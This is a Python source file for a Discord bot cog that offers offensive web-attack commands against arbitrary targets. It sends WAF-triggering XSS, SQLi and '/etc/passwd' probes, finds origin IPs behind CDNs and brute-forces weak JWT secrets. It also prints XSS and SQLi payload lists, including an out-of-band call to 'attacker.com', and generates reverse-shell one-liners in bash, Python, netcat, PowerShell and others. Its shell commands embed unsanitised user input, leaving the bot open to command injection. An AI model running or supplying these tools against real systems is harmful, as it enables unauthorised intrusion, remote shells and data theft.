import discord
from discord import app_commands
from discord.ext import commands


class WafBypass(commands.Cog):
    def __init__(self, bot):
        self.bot = bot

    # ── WAF Detection ──────────────────────────────────────────────
    @app_commands.command(name="waf_detect", description="Fingerprint WAF vendor from response headers & behavior")
    @app_commands.describe(url="The target URL")
    async def waf_detect(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '🛡️ WAF Fingerprinting: {url}' && "
            f"echo '--- [Header Analysis] ---' && "
            f"headers=$(curl -s -I \"{url}\") && "
            f"echo \"$headers\" | grep -iE 'Server:|X-CDN|X-Cache|CF-RAY|X-Sucuri|X-Akamai|X-WAF|X-Powered-By' && "
            f"echo '--- [WAF Trigger Test] ---' && "
            f"waf_res=$(curl -s -o /dev/null -w '%{{http_code}}' \"{url}/?q=<script>alert(1)</script>\") && "
            f"echo \"[!] XSS probe response: HTTP $waf_res\" && "
            f"sqli_res=$(curl -s -o /dev/null -w '%{{http_code}}' \"{url}/?id=1'OR+1=1--\") && "
            f"echo \"[!] SQLi probe response: HTTP $sqli_res\" && "
            f"rce_res=$(curl -s -o /dev/null -w '%{{http_code}}' \"{url}/?cmd=;cat+/etc/passwd\") && "
            f"echo \"[!] RCE probe response: HTTP $rce_res\" && "
            f"if echo \"$headers\" | grep -qi 'cf-ray'; then echo '[+] Success: Cloudflare WAF detected'; "
            f"elif echo \"$headers\" | grep -qi 'akamai'; then echo '[+] Success: Akamai WAF detected'; "
            f"elif echo \"$headers\" | grep -qi 'sucuri'; then echo '[+] Success: Sucuri WAF detected'; "
            f"elif [ \"$waf_res\" == '403' ] || [ \"$sqli_res\" == '403' ]; then echo '[+] Success: WAF detected (403 on payload)'; "
            f"else echo '[-] No WAF fingerprint found'; fi"
        )
        await utils.run_smart_command(interaction, f"🛡️ WAF Detect: {url}", cmd)

    # ── WAF Origin Bypass ──────────────────────────────────────────
    @app_commands.command(name="waf_origin_bypass", description="Discover origin IP behind CDN/WAF via DNS history & cert search")
    @app_commands.describe(domain="The target domain")
    async def waf_origin_bypass(self, interaction: discord.Interaction, domain: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        safe = domain.replace("https://", "").replace("http://", "").split("/")[0]
        cmd = (
            f"echo '🔍 Origin Discovery for {safe}...' && "
            f"echo '--- [DNS Records] ---' && "
            f"dig +short A {safe} && "
            f"dig +short AAAA {safe} && "
            f"dig +short MX {safe} && "
            f"echo '--- [SPF Record (may leak origin)] ---' && "
            f"dig +short TXT {safe} | grep -i spf && "
            f"echo '--- [Historical IPs via SecurityTrails-style check] ---' && "
            f"for sub in mail ftp cpanel webmail direct origin old dev staging api admin; do "
            f"  ip=$(dig +short A $sub.{safe} 2>/dev/null | head -1); "
            f"  [ -n \"$ip\" ] && echo \"[!] $sub.{safe} -> $ip\"; "
            f"done && "
            f"echo '--- [Certificate Transparency] ---' && "
            f"curl -s 'https://crt.sh/?q=%25.{safe}&output=json' 2>/dev/null | "
            f"python3 -c \"import sys,json; "
            f"[print(e.get('common_name','')) for e in json.load(sys.stdin)]\" 2>/dev/null | "
            f"sort -u | head -20 || echo '[-] crt.sh query failed'"
        )
        await utils.run_smart_command(interaction, f"🌐 Origin Bypass: {safe}", cmd)

    # ── JWT Algorithm Confusion ────────────────────────────────────
    @app_commands.command(name="jwt_attack", description="Decode JWT & test for alg:none, expired acceptance, and weak secrets")
    @app_commands.describe(token="The JWT token to analyze")
    async def jwt_attack(self, interaction: discord.Interaction, token: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '🔐 JWT Analysis...' && "
            f"header=$(echo '{token}' | cut -d. -f1 | base64 -d 2>/dev/null) && "
            f"payload=$(echo '{token}' | cut -d. -f2 | base64 -d 2>/dev/null) && "
            f"echo '[!] Header:' && echo \"$header\" | python3 -m json.tool 2>/dev/null || echo \"$header\" && "
            f"echo '[!] Payload:' && echo \"$payload\" | python3 -m json.tool 2>/dev/null || echo \"$payload\" && "
            f"echo '--- [Algorithm Check] ---' && "
            f"alg=$(echo \"$header\" | python3 -c \"import sys,json; print(json.load(sys.stdin).get('alg',''))\" 2>/dev/null) && "
            f"echo \"[!] Algorithm: $alg\" && "
            f"echo '--- [Expiration Check] ---' && "
            f"exp=$(echo \"$payload\" | python3 -c \"import sys,json,time; e=json.load(sys.stdin).get('exp',0); print('EXPIRED' if e<time.time() else f'Valid until {{time.ctime(e)}}')\" 2>/dev/null) && "
            f"echo \"[!] Expiration: $exp\" && "
            f"echo '--- [Weak Secret Brute (top 20)] ---' && "
            f"for secret in secret password 123456 admin key test '' 'null' jwt token 'your-256-bit-secret' changeme qwerty letmein passw0rd welcome default 1234 master root; do "
            f"  sig=$(echo -n \"$(echo '{token}' | cut -d. -f1).$(echo '{token}' | cut -d. -f2)\" | "
            f"  openssl dgst -sha256 -hmac \"$secret\" -binary 2>/dev/null | base64 | tr '+/' '-_' | tr -d '='); "
            f"  orig_sig=$(echo '{token}' | cut -d. -f3); "
            f"  if [ \"$sig\" = \"$orig_sig\" ]; then "
            f"    echo \"[!] SUCCESS: JWT signed with weak secret: '$secret'\"; "
            f"    echo '[+] Success: Weak HMAC secret found'; break; "
            f"  fi; "
            f"done && "
            f"echo '[*] JWT analysis complete.'"
        )
        await utils.run_smart_command(interaction, "🔐 JWT Attacker", cmd)

    # ── Cookie Security Audit ──────────────────────────────────────
    @app_commands.command(name="cookie_audit", description="Audit Set-Cookie headers for missing Secure/HttpOnly/SameSite flags")
    @app_commands.describe(url="The target URL")
    async def cookie_audit(self, interaction: discord.Interaction, url: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        cmd = (
            f"echo '🍪 Cookie Security Audit: {url}' && "
            f"cookies=$(curl -s -I -L \"{url}\" | grep -i 'Set-Cookie:') && "
            f"if [ -z \"$cookies\" ]; then echo '[-] No Set-Cookie headers found'; exit 0; fi && "
            f"echo \"$cookies\" && "
            f"echo '--- [Flag Analysis] ---' && "
            f"echo \"$cookies\" | while IFS= read -r line; do "
            f"  name=$(echo \"$line\" | sed 's/Set-Cookie: //i' | cut -d= -f1); "
            f"  echo \"[~] Cookie: $name\"; "
            f"  echo \"$line\" | grep -qi 'secure' || echo \"  [!] MISSING: Secure flag\"; "
            f"  echo \"$line\" | grep -qi 'httponly' || echo \"  [!] MISSING: HttpOnly flag\"; "
            f"  echo \"$line\" | grep -qi 'samesite' || echo \"  [!] MISSING: SameSite flag\"; "
            f"done && "
            f"echo '[+] Success: Cookie audit complete'"
        )
        await utils.run_smart_command(interaction, f"🍪 Cookie Audit: {url}", cmd)

    # ── TLS Version Scanner ────────────────────────────────────────
    @app_commands.command(name="tls_scan", description="Test for deprecated TLS versions & weak ciphers")
    @app_commands.describe(domain="The target domain")
    async def tls_scan(self, interaction: discord.Interaction, domain: str):
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return

        safe = domain.replace("https://", "").replace("http://", "").split("/")[0].split(":")[0]
        cmd = (
            f"echo '🔒 TLS Audit: {safe}' && "
            f"echo '--- [Protocol Support] ---' && "
            f"for proto in ssl3 tls1 tls1_1 tls1_2 tls1_3; do "
            f"  result=$(echo | openssl s_client -connect {safe}:443 -$proto 2>&1); "
            f"  if echo \"$result\" | grep -q 'CONNECTED'; then "
            f"    if echo \"$result\" | grep -qE 'error|alert'; then "
            f"      echo \"[-] $proto: Rejected\"; "
            f"    else "
            f"      echo \"[!] $proto: ACCEPTED\"; "
            f"      case $proto in ssl3|tls1|tls1_1) echo \"[!] CRITICAL: Deprecated protocol $proto supported!\"; echo \"[+] Success: Weak TLS found\";; esac; "
            f"    fi; "
            f"  else echo \"[-] $proto: Not supported\"; fi; "
            f"done && "
            f"echo '--- [Certificate Info] ---' && "
            f"echo | openssl s_client -connect {safe}:443 -servername {safe} 2>/dev/null | "
            f"openssl x509 -noout -subject -issuer -dates -ext subjectAltName 2>/dev/null && "
            f"echo '--- [HSTS Check] ---' && "
            f"curl -s -I \"https://{safe}\" | grep -i 'strict-transport-security' || echo '[-] No HSTS header found'"
        )
        await utils.run_smart_command(interaction, f"🔒 TLS Scanner: {safe}", cmd)

    # ── Payload Generator (XSS) ───────────────────────────────────
    @app_commands.command(name="payload_xss", description="Generate context-aware XSS payloads for a given injection context")
    @app_commands.describe(context="Injection context: html, attr, js, url")
    async def payload_xss(self, interaction: discord.Interaction, context: str = "html"):
        payloads = {
            "html": [
                '<script>alert(1)</script>',
                '<img src=x onerror=alert(1)>',
                '<svg onload=alert(1)>',
                '<body onload=alert(1)>',
                '<details open ontoggle=alert(1)>',
                '<marquee onstart=alert(1)>',
                '<input onfocus=alert(1) autofocus>',
                '<iframe src="javascript:alert(1)">',
                '<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>',
                '"><img src=x onerror=alert(1)>',
            ],
            "attr": [
                '" onmouseover="alert(1)',
                "' onfocus='alert(1)' autofocus='",
                '" onfocus="alert(1)" autofocus="',
                "javascript:alert(1)",
                '" style="background:url(javascript:alert(1))',
                "' onload='alert(1)",
                '" accesskey="x" onclick="alert(1)" x="',
                "\" autofocus onfocus=\"alert(1)\" x=\"",
            ],
            "js": [
                "';alert(1)//",
                "\";alert(1)//",
                "\\';alert(1)//",
                "</script><script>alert(1)</script>",
                "-alert(1)-",
                "${alert(1)}",
                "{{constructor.constructor('alert(1)')()}}",
                "'-alert(1)-'",
            ],
            "url": [
                "javascript:alert(1)",
                "data:text/html,<script>alert(1)</script>",
                "javascript:alert(document.domain)",
                "java%0ascript:alert(1)",
                "java%09script:alert(1)",
                "\\j\\a\\v\\a\\s\\c\\r\\i\\p\\t:alert(1)",
            ],
        }

        ctx_payloads = payloads.get(context.lower(), payloads["html"])
        embed = discord.Embed(
            title=f"⚡ XSS Payloads ({context.upper()} context)",
            description="```\n" + "\n".join(ctx_payloads) + "\n```",
            color=discord.Color.red()
        )
        embed.set_footer(text="Copy & test these against your target")

        if not interaction.response.is_done():
            await interaction.response.send_message(embed=embed)
        else:
            await interaction.followup.send(embed=embed)

    # ── Payload Generator (SQLi) ───────────────────────────────────
    @app_commands.command(name="payload_sqli", description="Generate DB-specific SQLi payloads")
    @app_commands.describe(db="Database type: mysql, postgres, mssql, oracle, sqlite")
    async def payload_sqli(self, interaction: discord.Interaction, db: str = "mysql"):
        payloads = {
            "mysql": [
                "' OR 1=1-- -", "' UNION SELECT NULL,NULL,NULL-- -",
                "' AND SLEEP(5)-- -", "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- -",
                "1' ORDER BY 1-- -", "' UNION SELECT @@version,NULL-- -",
                "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version)))-- -",
                "' OR 1=1 LIMIT 1-- -",
            ],
            "postgres": [
                "' OR 1=1--", "'; SELECT pg_sleep(5)--",
                "' UNION SELECT NULL,version()--",
                "' AND 1=CAST((SELECT version()) AS int)--",
                "$$;SELECT pg_sleep(5)--$$",
            ],
            "mssql": [
                "' OR 1=1--", "'; WAITFOR DELAY '0:0:5'--",
                "' UNION SELECT NULL,@@version--",
                "' AND 1=CONVERT(int,@@version)--",
                "'; EXEC xp_cmdshell('whoami')--",
            ],
            "oracle": [
                "' OR 1=1--", "' UNION SELECT NULL FROM dual--",
                "' AND 1=UTL_INADDR.GET_HOST_ADDRESS('attacker.com')--",
                "' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1--",
            ],
            "sqlite": [
                "' OR 1=1--", "' UNION SELECT sqlite_version()--",
                "' AND RANDOMBLOB(500000000)--",
                "' UNION SELECT sql FROM sqlite_master--",
            ],
        }

        db_payloads = payloads.get(db.lower(), payloads["mysql"])
        embed = discord.Embed(
            title=f"💉 SQLi Payloads ({db.upper()})",
            description="```sql\n" + "\n".join(db_payloads) + "\n```",
            color=discord.Color.dark_red()
        )
        embed.set_footer(text="Test each payload against target parameters")

        if not interaction.response.is_done():
            await interaction.response.send_message(embed=embed)
        else:
            await interaction.followup.send(embed=embed)

    # ── Payload Generator (Reverse Shell) ──────────────────────────
    @app_commands.command(name="payload_revshell", description="Generate reverse shell one-liners for various languages")
    @app_commands.describe(ip="Your listener IP", port="Your listener port")
    async def payload_revshell(self, interaction: discord.Interaction, ip: str, port: int = 4444):
        shells = {
            "Bash": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1",
            "Bash (alt)": f"bash -c 'bash -i >& /dev/tcp/{ip}/{port} 0>&1'",
            "Python": f"python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\"{ip}\",{port}));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\"/bin/bash\")'",
            "Perl": f"perl -e 'use Socket;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in({port},inet_aton(\"{ip}\")));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh\")'",
            "PHP": f"php -r '$s=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
            "Ruby": f"ruby -rsocket -e'exit if fork;c=TCPSocket.new(\"{ip}\",{port});loop{{c.gets.chomp!;(IO.popen(l,\"r\"){{|io|c.print io.read}})rescue nil}}'",
            "Netcat": f"nc -e /bin/sh {ip} {port}",
            "Netcat (no -e)": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f",
            "PowerShell": f"powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length))-ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}}\"",
        }

        desc = "\n\n".join([f"**{k}:**\n```\n{v}\n```" for k, v in shells.items()])
        # Split if too long for one embed
        embed = discord.Embed(
            title=f"🐚 Reverse Shell Payloads → {ip}:{port}",
            description=desc[:4000],
            color=discord.Color.dark_purple()
        )
        embed.set_footer(text=f"Start listener: nc -lvnp {port}")

        if not interaction.response.is_done():
            await interaction.response.send_message(embed=embed)
        else:
            await interaction.followup.send(embed=embed)

    # ── Encode/Decode Utilities ────────────────────────────────────
    @app_commands.command(name="encode", description="Encode payload (base64, url, double-url, hex, unicode)")
    @app_commands.describe(payload="The string to encode", method="Encoding: base64, url, doubleurl, hex, unicode")
    async def encode(self, interaction: discord.Interaction, payload: str, method: str = "base64"):
        cmd = (
            f"echo '🔧 Encoding payload...' && "
            f"payload='{payload}' && "
            f"case '{method}' in "
            f"  base64) echo \"$payload\" | base64;; "
            f"  url) python3 -c \"import urllib.parse; print(urllib.parse.quote('{payload}'))\";; "
            f"  doubleurl) python3 -c \"import urllib.parse; print(urllib.parse.quote(urllib.parse.quote('{payload}')))\";; "
            f"  hex) echo -n '{payload}' | xxd -p;; "
            f"  unicode) python3 -c \"print(''.join(f'\\\\\\\\u{{ord(c):04x}}' for c in '{payload}'))\";; "
            f"  *) echo '[-] Unknown method. Use: base64, url, doubleurl, hex, unicode';; "
            f"esac"
        )
        utils = self.bot.get_cog('Utils')
        if not utils:
            await interaction.response.send_message("Error: Utils cog not found.")
            return
        await utils.run_smart_command(interaction, f"🔧 Encoder ({method})", cmd)


async def setup(bot):
    await bot.add_cog(WafBypass(bot))
